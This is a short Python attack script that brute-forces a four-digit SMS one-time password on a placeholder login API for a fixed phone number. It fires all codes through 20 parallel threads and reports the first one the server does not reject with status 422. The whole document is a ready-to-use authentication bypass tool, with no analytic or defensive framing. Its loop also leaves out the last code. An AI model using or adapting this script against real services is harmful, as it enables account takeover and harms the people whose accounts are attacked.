import requests
from concurrent.futures import ThreadPoolExecutor, as_completed

headers = {
    'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:140.0) Gecko/20100101 Firefox/140.0',
    'Accept': 'application/json, text/plain, */*',
    'Content-Type': 'application/json',
    'Connection': 'keep-alive',
}

url = 'https://target.tld/api/v1/auth/otp'
cellphone = '09123456789'
found = False

def send_request(code):
    code_str = str(code).zfill(4)
    json_data = {
        'code': code_str,
        'cellphone': cellphone,
    }

    try:
        response = requests.post(url, headers=headers, json=json_data, timeout=9)
        if response.status_code != 422:
            return code_str
    except Exception as e:
        print(f"[ERROR] Code: {code_str} -> {e}")
    return None

def main():
    with ThreadPoolExecutor(max_workers=20) as executor:
        futures = {executor.submit(send_request, code): code for code in range(9999)}
        for future in as_completed(futures):
            result = future.result()
            if result:
                print(f"[SUCCESS] Code: {result}")
                executor.shutdown(wait=False, cancel_futures=True)
                break

if __name__ == "__main__":
    main()